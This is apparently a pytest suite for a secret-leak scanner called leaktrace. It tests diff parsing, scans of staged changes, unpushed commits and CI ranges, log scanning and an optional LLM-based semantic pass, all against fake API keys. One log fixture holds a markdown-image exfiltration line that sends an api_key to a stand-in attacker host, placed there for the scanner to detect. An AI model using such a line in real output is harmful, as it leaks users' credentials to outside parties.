from __future__ import annotations

import builtins
import os
import subprocess
from pathlib import Path

import pytest

from leaktrace.config import AppConfig, ScannerSettings
from leaktrace.detector import Detector
from leaktrace.errors import ScannerError, SemanticUnavailableError
from leaktrace.git_scanner import (
    AddedLineUnit,
    classify_log_bytes,
    collect_log_files,
    parse_ci_range,
    parse_unified_diff,
    scan_ci_range,
    scan_logs,
    scan_staged,
    scan_unpushed,
    split_log_lines,
    split_semantic_blocks,
)
from leaktrace.memory_store import ProvenanceMemory
from leaktrace.models import (
    SemanticFinding,
    SemanticResult,
    SemanticStatus,
    mask_secret,
)
from leaktrace.semantic import SEMANTIC_PROBE_TEXT, SemanticGuard

OPENAI_KEY = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2"
ANTHROPIC_KEY = "sk-ant-api03-" + "Zz9Yy8Xx7Ww6Vv5Uu4Tt3Ss2"
LONG_SECRET = "Zt9Qw3Er8Ty2Ui7Op4As6Df1Gh5Jk0LmNp2Rs5Tu8VwXa7Bc"


def _git(repo: Path, *args: str, check: bool = True) -> subprocess.CompletedProcess:
    env = dict(os.environ)
    env.update(
        {
            "LC_ALL": "C",
            "GIT_TERMINAL_PROMPT": "0",
            "GIT_CONFIG_NOSYSTEM": "1",
        }
    )
    return subprocess.run(
        ["git", *args],
        cwd=repo,
        env=env,
        capture_output=True,
        text=True,
        check=check,
    )


def _init_repo(path: Path) -> Path:
    path.mkdir(parents=True, exist_ok=True)
    _git(path, "init", "-b", "main")
    _git(path, "config", "user.name", "Test User")
    _git(path, "config", "user.email", "test@example.com")
    _git(path, "config", "commit.gpgsign", "false")
    return path


def _write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def _commit(repo: Path, message: str) -> str:
    _git(repo, "add", "-A")
    _git(repo, "commit", "-m", message)
    return _git(repo, "rev-parse", "HEAD").stdout.strip()


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    return _init_repo(tmp_path / "repo")


@pytest.fixture
def memory():
    store = ProvenanceMemory(":memory:")
    yield store
    store.close()


class StubSemantic:
    def __init__(
        self,
        *,
        findings: list[SemanticFinding] | None = None,
        status: SemanticStatus | None = None,
        strict: bool = False,
        use_ollama: bool = True,
    ) -> None:
        self.use_ollama = use_ollama
        self.strict = strict
        self.model = "stub-model"
        self.calls: list[str] = []
        self._findings = list(findings or [])
        self._status = status or SemanticStatus(
            requested=True, used=True, fallback=False, model="stub-model"
        )

    def analyze(self, text: str) -> SemanticResult:
        self.calls.append(text)
        if not self._status.requested or not self._status.used:
            return SemanticResult(status=self._status, findings=[])
        return SemanticResult(status=self._status, findings=list(self._findings))


# ---------------------------------------------------------------------------
# Pure helpers: diff parsing
# ---------------------------------------------------------------------------


def test_parse_unified_diff_handles_headers_renames_binary_and_plus_content():
    diff = (
        "diff --git a/old.py b/new name.py\n"
        "similarity index 90%\n"
        "rename from old.py\n"
        "rename to new name.py\n"
        "--- a/old.py\n"
        "+++ b/new name.py\n"
        "@@ -1,0 +2,2 @@ def fn():\n"
        "+line one\n"
        "+line two\n"
        "@@ -10,0 +11,0 @@\n"
        "@@ -20 +21 @@\n"
        "-old line\n"
        "+replacement\n"
        "\\ No newline at end of file\n"
        "diff --git a/deleted.txt b/deleted.txt\n"
        "deleted file mode 100644\n"
        "--- a/deleted.txt\n"
        "+++ /dev/null\n"
        "@@ -1 +0,0 @@\n"
        "-removed secret\n"
        "diff --git a/image.png b/image.png\n"
        "new file mode 100644\n"
        "Binary files /dev/null and b/image.png differ\n"
        "diff --git a/plus.txt b/plus.txt\n"
        "new file mode 100644\n"
        "--- /dev/null\n"
        "+++ b/plus.txt\n"
        "@@ -0,0 +1,2 @@\n"
        "+++ b/not-a-header\n"
        "+real line\n"
        "diff --git a/tabbed.txt b/tabbed.txt\n"
        "new file mode 100644\n"
        "--- /dev/null\n"
        "+++ b/tabbed name.txt\t\n"
        "@@ -0,0 +1 @@\n"
        "+tabbed\n"
        'diff --git "a/caf\\303\\251.txt" "b/caf\\303\\251.txt"\n'
        "new file mode 100644\n"
        "--- /dev/null\n"
        '+++ "b/caf\\303\\251.txt"\n'
        "@@ -0,0 +1 @@\n"
        "+bonjour\n"
    )
    parsed = parse_unified_diff(diff)
    assert parsed.units == (
        AddedLineUnit("new name.py", 2, "line one\nline two"),
        AddedLineUnit("new name.py", 21, "replacement"),
        AddedLineUnit("plus.txt", 1, "++ b/not-a-header\nreal line"),
        AddedLineUnit("tabbed name.txt", 1, "tabbed"),
        AddedLineUnit("café.txt", 1, "bonjour"),
    )
    assert parsed.files == {
        "new name.py",
        "plus.txt",
        "tabbed name.txt",
        "café.txt",
    }


def test_parse_unified_diff_empty_and_no_added_lines():
    assert parse_unified_diff("").units == ()
    diff = (
        "diff --git a/a.txt b/a.txt\n"
        "--- a/a.txt\n"
        "+++ b/a.txt\n"
        "@@ -1 +1 @@\n"
        "-gone\n"
    )
    assert parse_unified_diff(diff).units == ()


def test_split_semantic_blocks_is_line_aligned_and_hard_splits():
    text = "a" * 10 + "\n" + "b" * 10 + "\n" + "c" * 30
    blocks = split_semantic_blocks(text, max_chars=20)
    assert [block.start_line for block in blocks] == [0, 1, 2, 2]
    assert "".join(block.text for block in blocks) == text
    assert all(len(block.text) <= 20 for block in blocks)


# ---------------------------------------------------------------------------
# Staged scanning
# ---------------------------------------------------------------------------


def test_scan_staged_detects_added_secret_with_env_origin(repo, memory):
    memory.record(OPENAI_KEY, "OPENAI_API_KEY", "ENV_FILE", ".env:4")
    line = f'OPENAI_API_KEY = "{OPENAI_KEY}"'
    _write(repo / "app.py", f"# config\n{line}\n")
    _write(repo / "clean.py", "print('ok')\n")
    _git(repo, "add", "app.py", "clean.py")

    report = scan_staged(repo, Detector(), memory)

    assert report.mode == "staged"
    assert report.commits_scanned == 0
    assert report.blocks_scanned == 2
    assert report.files_scanned == 2
    assert report.warnings == []
    assert report.semantic is not None and report.semantic.requested is False
    assert len(report.findings) == 1
    finding = report.findings[0]
    assert finding.secret_type == "OPENAI_API_KEY"
    assert finding.masked_value == mask_secret(OPENAI_KEY)
    assert finding.destination_file == "app.py"
    assert finding.destination_line == 2
    assert finding.destination_column == 19
    assert finding.match_kind == "exact"
    assert finding.commit is None
    assert finding.detector == "regex"
    assert finding.origins[0].source_type == "ENV_FILE"
    assert finding.origins[0].source_location == ".env:4"
    assert finding.remediation[0].startswith("# Treat this as compromised")
    assert "git restore --staged -- app.py" in finding.remediation
    assert "leaktrace scan --staged" in finding.remediation


def test_scan_staged_unborn_branch_works(repo, memory):
    _write(repo / "app.py", f'KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")

    report = scan_staged(repo, Detector(), memory)

    assert len(report.findings) == 1
    finding = report.findings[0]
    assert finding.destination_file == "app.py"
    assert finding.destination_line == 1
    assert finding.match_kind == "unmatched"
    assert finding.origins == []


def test_scan_staged_removed_only_secret_is_not_flagged(repo, memory):
    _write(repo / "app.py", f'KEY = "{OPENAI_KEY}"\nother = 1\n')
    _commit(repo, "initial")
    _write(repo / "app.py", "other = 1\n")
    _git(repo, "add", "app.py")

    report = scan_staged(repo, Detector(), memory)

    assert report.findings == []


def test_scan_staged_multiple_hunks_and_plus_prefixed_content(repo, memory):
    base_lines = [f"line {index}" for index in range(1, 13)]
    _write(repo / "app.py", "\n".join(base_lines) + "\n")
    _commit(repo, "base")
    updated = list(base_lines)
    updated.insert(1, f'FIRST = "{OPENAI_KEY}"')
    updated.insert(6, f'SECOND = "{ANTHROPIC_KEY}"')
    _write(repo / "app.py", "\n".join(updated) + "\n")
    _write(repo / "notes.txt", "++ b/not-a-header\n" f'KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py", "notes.txt")

    report = scan_staged(repo, Detector(), memory)

    by_file: dict[str, list] = {}
    for finding in report.findings:
        by_file.setdefault(finding.destination_file, []).append(finding)
    assert [item.destination_line for item in by_file["app.py"]] == [2, 7]
    assert [item.destination_line for item in by_file["notes.txt"]] == [2]
    assert report.blocks_scanned == 3
    assert report.files_scanned == 2


def test_scan_staged_partial_lineage_without_deterministic_match(repo, memory):
    memory.record(LONG_SECRET, "GENERIC_SECRET", "ENV_FILE", ".env:2")
    fragment = LONG_SECRET[3:18]
    _write(repo / "log.txt", f"leaked value {fragment} here\n")
    _git(repo, "add", "log.txt")

    report = scan_staged(repo, Detector(), memory)

    assert len(report.findings) == 1
    finding = report.findings[0]
    assert finding.match_kind == "partial"
    assert finding.detector == "memory"
    assert finding.confidence == 0.70
    assert finding.secret_type == "GENERIC_SECRET"
    assert finding.masked_value == mask_secret(LONG_SECRET)
    assert finding.origins[0].source_location == ".env:2"
    assert finding.destination_line == 1
    assert finding.destination_column == len("leaked value ") + 1


def test_scan_staged_outside_git_raises(tmp_path, memory):
    plain = tmp_path / "plain"
    plain.mkdir()
    with pytest.raises(ScannerError):
        scan_staged(plain, Detector(), memory)
    missing = tmp_path / "missing-dir"
    with pytest.raises(ScannerError, match="does not exist"):
        scan_staged(missing, Detector(), memory)


# ---------------------------------------------------------------------------
# Unpushed scanning
# ---------------------------------------------------------------------------


def test_scan_unpushed_with_remote_only_flags_new_commits(tmp_path, memory):
    remote = tmp_path / "remote.git"
    subprocess.run(
        ["git", "init", "--bare", "-b", "main", str(remote)],
        check=True,
        capture_output=True,
    )
    repo = _init_repo(tmp_path / "repo")
    _git(repo, "remote", "add", "origin", str(remote))
    _write(repo / "base.py", f'BASE_KEY = "{OPENAI_KEY}"\n')
    _commit(repo, "base with secret")
    _git(repo, "push", "-u", "origin", "main")
    _write(repo / "new.py", "first line\n" f'NEW_KEY = "{ANTHROPIC_KEY}"\n')
    new_sha = _commit(repo, "new secret commit")

    memory.record(OPENAI_KEY, "OPENAI_API_KEY", "ENV_FILE", ".env:1")
    memory.record(ANTHROPIC_KEY, "ANTHROPIC_API_KEY", "ENV_FILE", ".env:2")
    report = scan_unpushed(repo, Detector(), memory)

    assert report.mode == "unpushed"
    assert report.commits_scanned == 1
    assert report.files_scanned == 1
    assert report.blocks_scanned == 1
    assert report.warnings == []
    assert len(report.findings) == 1
    finding = report.findings[0]
    assert finding.commit == new_sha
    assert finding.destination_file == "new.py"
    assert finding.destination_line == 2
    assert finding.match_kind == "exact"
    assert finding.origins[0].source_location == ".env:2"
    assert "leaktrace scan --unpushed" in finding.remediation


def test_scan_unpushed_without_remote_scans_all_non_merge_commits(repo, memory):
    _write(repo / "a.py", f'KEY_A = "{OPENAI_KEY}"\n')
    sha_a = _commit(repo, "add a")
    _write(repo / "b.py", f'KEY_B = "{ANTHROPIC_KEY}"\n')
    sha_b = _commit(repo, "add b")
    _git(repo, "checkout", "-b", "feature")
    _write(repo / "c.py", f'KEY_C = "{OPENAI_KEY}"\n')
    sha_c = _commit(repo, "add c")
    _git(repo, "checkout", "main")
    _write(repo / "main.txt", "clean main change\n")
    _commit(repo, "main clean change")
    _git(repo, "merge", "--no-ff", "feature", "-m", "merge feature")

    report = scan_unpushed(repo, Detector(), memory)

    assert "No remote-tracking branch; scanning all reachable non-merge commits" in report.warnings
    assert report.commits_scanned == 4
    by_commit: dict[str, list] = {}
    for finding in report.findings:
        by_commit.setdefault(finding.commit, []).append(finding)
    assert set(by_commit) == {sha_a, sha_b, sha_c}
    assert by_commit[sha_a][0].destination_file == "a.py"
    assert by_commit[sha_b][0].destination_file == "b.py"
    assert by_commit[sha_c][0].destination_file == "c.py"
    assert all(finding.match_kind == "unmatched" for finding in report.findings)


def test_scan_unpushed_secret_added_then_deleted_stays_reported(repo, memory):
    _write(repo / "secret.py", f'KEY = "{OPENAI_KEY}"\n')
    sha = _commit(repo, "add secret")
    _write(repo / "secret.py", "clean = 1\n")
    _commit(repo, "remove secret")

    report = scan_unpushed(repo, Detector(), memory)

    assert len(report.findings) == 1
    assert report.findings[0].commit == sha
    assert report.findings[0].destination_file == "secret.py"
    assert report.commits_scanned == 2


def test_scan_unpushed_accepts_git_refnames_with_braces(repo, memory):
    _write(repo / "base.txt", "clean\n")
    _commit(repo, "base")
    _git(repo, "update-ref", "refs/remotes/origin/feature-{x}", "HEAD")
    _write(repo / "secret.py", f'KEY = "{OPENAI_KEY}"\n')
    sha = _commit(repo, "secret commit")

    report = scan_unpushed(repo, Detector(), memory)

    assert report.warnings == []
    assert len(report.findings) == 1
    assert report.findings[0].commit == sha
    assert report.findings[0].destination_file == "secret.py"


def test_scan_unpushed_no_commits_returns_clean_with_warning(repo, memory):
    report = scan_unpushed(repo, Detector(), memory)

    assert report.findings == []
    assert report.commits_scanned == 0
    assert report.files_scanned == 0
    assert report.warnings == ["No commits to scan"]


# ---------------------------------------------------------------------------
# CI range scanning
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "value",
    [
        "",
        "main",
        "main...feature",
        "..feature",
        "main..",
        "main..feature..extra",
        " main..feature",
        "main..feature ",
        "main ..feature",
        "main.. feature",
        "-main..feature",
        "main..-feature",
        "main..feature\t",
    ],
)
def test_parse_ci_range_rejects_invalid_values(value):
    with pytest.raises(ScannerError):
        parse_ci_range(value)


def test_parse_ci_range_accepts_two_refs():
    assert parse_ci_range("main..feature") == ("main", "feature")
    assert parse_ci_range("origin/main..HEAD~1") == ("origin/main", "HEAD~1")


def test_scan_ci_range_only_reports_pr_introduced_changes(tmp_path, memory):
    repo = _init_repo(tmp_path / "repo")
    _write(repo / "base.py", f'BASE_KEY = "{OPENAI_KEY}"\nvalue = 1\n')
    _write(repo / "old.py", "removed = 1\n")
    _commit(repo, "base")
    _git(repo, "checkout", "-b", "feature")
    _git(repo, "rm", "old.py")
    _commit(repo, "delete old file")
    _write(repo / "feature.py", "comment\n" f'FEATURE_KEY = "{ANTHROPIC_KEY}"\n')
    _commit(repo, "add feature secret")
    _write(repo / "base.py", f'BASE_KEY = "{OPENAI_KEY}"\nvalue = 2\n')
    head_sha = _commit(repo, "modify base file without new secret")
    _git(repo, "checkout", "main")
    _write(repo / "main_only.py", f'MAIN_KEY = "{OPENAI_KEY}"\n')
    _commit(repo, "main extra commit")

    memory.record(OPENAI_KEY, "OPENAI_API_KEY", "ENV_FILE", ".env:1")
    memory.record(ANTHROPIC_KEY, "ANTHROPIC_API_KEY", "ENV_FILE", ".env:2")
    report = scan_ci_range(repo, "main", "feature", Detector(), memory)

    assert report.mode == "ci"
    assert report.commits_scanned == 3
    assert len(report.findings) == 1
    finding = report.findings[0]
    assert finding.destination_file == "feature.py"
    assert finding.destination_line == 2
    assert finding.commit == head_sha
    assert finding.match_kind == "exact"
    assert finding.origins[0].source_location == ".env:2"
    assert "leaktrace scan --ci --range main..feature" in finding.remediation


def test_scan_ci_range_errors(tmp_path, repo, memory):
    _write(repo / "a.txt", "clean\n")
    _commit(repo, "base")
    _git(repo, "checkout", "--orphan", "other")
    _git(repo, "rm", "-rf", "--cached", ".")
    (repo / "a.txt").unlink()
    _write(repo / "other.txt", "clean other\n")
    _commit(repo, "orphan commit")

    with pytest.raises(ScannerError):
        scan_ci_range(repo, "main", "other", Detector(), memory)
    with pytest.raises(ScannerError):
        scan_ci_range(repo, "no-such-ref", "main", Detector(), memory)
    with pytest.raises(ScannerError):
        scan_ci_range(repo, "-main", "other", Detector(), memory)


# ---------------------------------------------------------------------------
# Log scanning and helpers
# ---------------------------------------------------------------------------


def test_split_log_lines_and_classify_bytes():
    assert split_log_lines("a\r\nb\n\nc") == ["a", "b", "", "c"]
    assert split_log_lines("") == []
    assert split_log_lines("only\n") == ["only"]
    assert classify_log_bytes(b"hello", 10) is None
    assert classify_log_bytes(b"hello\x00world", 100) == "binary file"
    assert "exceeds" in (classify_log_bytes(b"x" * 11, 10) or "")


def test_collect_log_files_skips_unsafe_entries(tmp_path):
    workspace = tmp_path / "ws"
    logs = workspace / "logs"
    (logs / "sub").mkdir(parents=True)
    (logs / ".git").mkdir()
    _write(logs / ".git" / "ignored.log", f'KEY = "{OPENAI_KEY}"\n')
    _write(logs / "a.log", "hello\n")
    _write(logs / "sub" / "b.log", "world\n")
    (logs / "binary.log").write_bytes(b"abc\x00def")
    (logs / "big.log").write_text("x" * 200, encoding="utf-8")
    (logs / "link.log").symlink_to(logs / "a.log")

    files, warnings = collect_log_files(
        logs, max_bytes=100, workspace_root=workspace
    )

    names = sorted(path.relative_to(logs).as_posix() for path, _ in files)
    assert names == ["a.log", "sub/b.log"]
    assert any("binary.log" in item and "binary" in item for item in warnings)
    assert any("big.log" in item and "oversized" in item for item in warnings)
    assert any("link.log" in item and "symbolic link" in item for item in warnings)
    assert not any("ignored" in item for item in warnings)


def test_scan_logs_single_file_detection_line_and_remediation(tmp_path, memory):
    workspace = tmp_path / "ws"
    logs = workspace / "logs"
    logs.mkdir(parents=True)
    memory.record(OPENAI_KEY, "OPENAI_API_KEY", "ENV_FILE", ".env:3")
    log_file = logs / "app.log"
    payload = (
        b"first line\n"
        b"second line\n"
        b"OPENAI_API_KEY=" + OPENAI_KEY.encode() + b"\r\n"
    )
    log_file.write_bytes(payload)

    report = scan_logs(log_file, workspace, Detector(), memory)

    assert report.mode == "log"
    assert report.commits_scanned == 0
    assert report.files_scanned == 1
    assert report.blocks_scanned == 3
    assert len(report.findings) == 1
    finding = report.findings[0]
    assert finding.destination_file == "logs/app.log"
    assert finding.destination_line == 3
    assert finding.destination_column == len("OPENAI_API_KEY=") + 1
    assert finding.match_kind == "exact"
    assert finding.origins[0].source_type == "ENV_FILE"
    assert finding.commit is None
    assert "leaktrace scan --log" in finding.remediation[-1]
    assert str(log_file) in finding.remediation[-1] or "app.log" in finding.remediation[-1]


def test_scan_logs_detects_markdown_image_exfiltration(tmp_path, memory):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    log_file = workspace / "access.log"
    log_file.write_text(
        f"GET /ok\n![x](https://evil.example/collect?api_key={LONG_SECRET})\n",
        encoding="utf-8",
    )

    report = scan_logs(log_file, workspace, Detector(), memory)

    assert len(report.findings) == 1
    finding = report.findings[0]
    assert finding.destination_line == 2
    assert finding.context == "markdown_image"
    assert finding.secret_type in {"GENERIC_SECRET", "HIGH_ENTROPY_SECRET"}
    assert finding.masked_value != LONG_SECRET
    assert LONG_SECRET not in finding.masked_value


def test_scan_logs_partial_lineage(tmp_path, memory):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    memory.record(LONG_SECRET, "GENERIC_SECRET", "ENV_FILE", ".env:5")
    fragment = LONG_SECRET[3:18]
    log_file = workspace / "leak.log"
    log_file.write_text(f"tokenish value {fragment} end\n", encoding="utf-8")

    report = scan_logs(log_file, workspace, Detector(), memory)

    assert len(report.findings) == 1
    finding = report.findings[0]
    assert finding.match_kind == "partial"
    assert finding.secret_type == "GENERIC_SECRET"
    assert finding.detector == "memory"
    assert finding.origins[0].source_location == ".env:5"


def test_scan_logs_directory_recursive_skips_and_counts(tmp_path, memory):
    workspace = tmp_path / "ws"
    logs = workspace / "logs"
    (logs / "sub").mkdir(parents=True)
    _write(logs / "a.log", f'KEY = "{OPENAI_KEY}"\nclean\n')
    _write(logs / "sub" / "b.log", f'KEY = "{ANTHROPIC_KEY}"\n')
    (logs / "bin.log").write_bytes(b"abc\x00" + OPENAI_KEY.encode())
    (logs / "big.log").write_text("x" * 2000, encoding="utf-8")
    (logs / "link.log").symlink_to(logs / "a.log")
    _write(logs / ".git" / "hidden.log", f'KEY = "{OPENAI_KEY}"\n')

    config = AppConfig(scanner=ScannerSettings(max_log_bytes=1024))
    report = scan_logs(logs, workspace, Detector(), memory, config=config)

    assert report.files_scanned == 2
    assert report.blocks_scanned == 3
    assert [finding.destination_file for finding in report.findings] == [
        "logs/a.log",
        "logs/sub/b.log",
    ]
    assert [finding.destination_line for finding in report.findings] == [1, 1]
    assert any("bin.log" in item and "binary" in item for item in report.warnings)
    assert any("big.log" in item and "oversized" in item for item in report.warnings)
    assert any("link.log" in item and "symbolic link" in item for item in report.warnings)


def test_scan_logs_empty_directory_and_outside_workspace(tmp_path, memory):
    workspace = tmp_path / "ws"
    empty = workspace / "empty"
    empty.mkdir(parents=True)

    report = scan_logs(empty, workspace, Detector(), memory)
    assert report.findings == []
    assert report.warnings == ["No log files found"]
    assert report.files_scanned == 0
    assert report.blocks_scanned == 0

    outside = tmp_path / "outside.log"
    outside.write_text(f'KEY = "{OPENAI_KEY}"\n', encoding="utf-8")
    report_out = scan_logs(outside, workspace, Detector(), memory)
    assert len(report_out.findings) == 1
    assert report_out.findings[0].destination_file == outside.resolve().as_posix()


def test_scan_logs_top_level_symlink_is_followed(tmp_path, memory):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    real = workspace / "real.log"
    real.write_text(f'KEY = "{OPENAI_KEY}"\n', encoding="utf-8")
    link = workspace / "link.log"
    link.symlink_to(real)

    report = scan_logs(link, workspace, Detector(), memory)

    assert len(report.findings) == 1
    assert report.findings[0].destination_file == "real.log"


def test_scan_logs_explicit_errors(tmp_path, memory):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    missing = workspace / "missing.log"
    with pytest.raises(ScannerError, match="does not exist"):
        scan_logs(missing, workspace, Detector(), memory)

    binary = workspace / "binary.log"
    binary.write_bytes(b"abc\x00def")
    with pytest.raises(ScannerError, match="binary file"):
        scan_logs(binary, workspace, Detector(), memory)

    big = workspace / "big.log"
    big.write_text("x" * 2000, encoding="utf-8")
    config = AppConfig(scanner=ScannerSettings(max_log_bytes=1024))
    with pytest.raises(ScannerError, match="exceeds"):
        scan_logs(big, workspace, Detector(), memory, config=config)

    special = workspace / "pipe.log"
    if hasattr(os, "mkfifo"):
        os.mkfifo(special)
        with pytest.raises(ScannerError, match="not a regular file"):
            scan_logs(special, workspace, Detector(), memory)

    unreadable = workspace / "unreadable.log"
    unreadable.write_text("hello\n", encoding="utf-8")
    real_open = builtins.open

    def fake_open(file, *args, **kwargs):
        if Path(file) == unreadable and args and "r" in str(args[0]):
            raise PermissionError("denied")
        return real_open(file, *args, **kwargs)

    original = builtins.open
    builtins.open = fake_open
    try:
        with pytest.raises(ScannerError, match="unreadable"):
            scan_logs(unreadable, workspace, Detector(), memory)
    finally:
        builtins.open = original


def test_scan_logs_directory_unreadable_file_fails_closed(tmp_path, memory):
    workspace = tmp_path / "ws"
    logs = workspace / "logs"
    logs.mkdir(parents=True)
    blocked = logs / "blocked.log"
    blocked.write_text("hello\n", encoding="utf-8")
    real_open = builtins.open

    def fake_open(file, *args, **kwargs):
        if Path(file) == blocked and args and "r" in str(args[0]):
            raise PermissionError("denied")
        return real_open(file, *args, **kwargs)

    builtins.open = fake_open
    try:
        with pytest.raises(ScannerError, match="unreadable"):
            scan_logs(logs, workspace, Detector(), memory)
    finally:
        builtins.open = real_open


# ---------------------------------------------------------------------------
# Semantic pass
# ---------------------------------------------------------------------------


def test_scanner_semantic_findings_and_block_lines(repo, memory):
    workspace = repo
    added_lines = [f"clean line {index:03d} " + ("abc " * 25) for index in range(1, 131)]
    _write(repo / "doc.md", "\n".join(added_lines) + "\n")
    _git(repo, "add", "doc.md")
    added_text = "\n".join(added_lines)
    expected_lines = [
        1 + block.start_line for block in split_semantic_blocks(added_text)
    ]
    assert len(expected_lines) >= 2
    stub = StubSemantic(
        findings=[
            SemanticFinding(
                secret_type="LEAKED_SYSTEM_PROMPT",
                confidence=0.82,
                explanation="reveals hidden instructions",
            )
        ]
    )

    report = scan_staged(repo, Detector(), memory, semantic=stub)

    assert report.semantic is not None
    assert report.semantic.requested is True
    assert report.semantic.used is True
    assert report.semantic.model == "stub-model"
    assert len(stub.calls) == len(expected_lines)
    assert all(len(call) <= 12000 for call in stub.calls)
    semantic_findings = [
        finding for finding in report.findings if finding.match_kind == "semantic"
    ]
    assert [finding.destination_line for finding in semantic_findings] == expected_lines
    for finding in semantic_findings:
        assert finding.destination_file == "doc.md"
        assert finding.destination_column == 1
        assert finding.detector == "ollama"
        assert finding.masked_value == "n/a (semantic)"
        assert finding.secret_type == "LEAKED_SYSTEM_PROMPT"
        assert finding.explanation == "reveals hidden instructions"
        assert finding.origins == []
        assert finding.remediation[0] == (
            "# Remove the disclosed content and rotate any credentials it exposes."
        )
        assert "leaktrace scan --staged" in finding.remediation


def test_scanner_semantic_fallback_warns_once_and_strict_raises(tmp_path, memory):
    workspace = tmp_path / "ws"
    logs = workspace / "logs"
    logs.mkdir(parents=True)
    _write(logs / "a.log", f'KEY = "{OPENAI_KEY}"\nline two\nline three\n')
    fallback_status = SemanticStatus(
        requested=True,
        used=False,
        fallback=True,
        model="stub-model",
        error="ConnectError: connection refused",
    )
    stub = StubSemantic(status=fallback_status)

    report = scan_logs(logs, workspace, Detector(), memory, semantic=stub)

    assert len(report.findings) == 1
    assert report.semantic is not None
    assert report.semantic.fallback is True
    fallback_warnings = [
        item
        for item in report.warnings
        if item.startswith("Ollama unavailable; deterministic scan only:")
    ]
    assert fallback_warnings == [
        "Ollama unavailable; deterministic scan only: ConnectError: connection refused"
    ]

    strict_stub = StubSemantic(status=fallback_status, strict=True)
    with pytest.raises(SemanticUnavailableError):
        scan_logs(logs, workspace, Detector(), memory, semantic=strict_stub)


def test_scanner_semantic_strict_whitespace_only_log_probes_once(tmp_path, memory):
    workspace = tmp_path / "ws"
    logs = workspace / "logs"
    logs.mkdir(parents=True)
    (logs / "blank.log").write_text("   \n\t\n", encoding="utf-8")
    fallback_status = SemanticStatus(
        requested=True,
        used=False,
        fallback=True,
        model="stub-model",
        error="offline",
    )
    stub = StubSemantic(status=fallback_status, strict=True)

    with pytest.raises(SemanticUnavailableError):
        scan_logs(logs, workspace, Detector(), memory, semantic=stub)

    assert stub.calls == [SEMANTIC_PROBE_TEXT]


def test_scanner_disabled_semantic_makes_no_calls(tmp_path, memory):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    log_file = workspace / "a.log"
    log_file.write_text(f'KEY = "{OPENAI_KEY}"\n', encoding="utf-8")
    disabled = SemanticGuard(use_ollama=False)
    report = scan_logs(log_file, workspace, Detector(), memory, semantic=disabled)
    assert report.semantic is not None
    assert report.semantic.requested is False
    assert len(report.findings) == 1
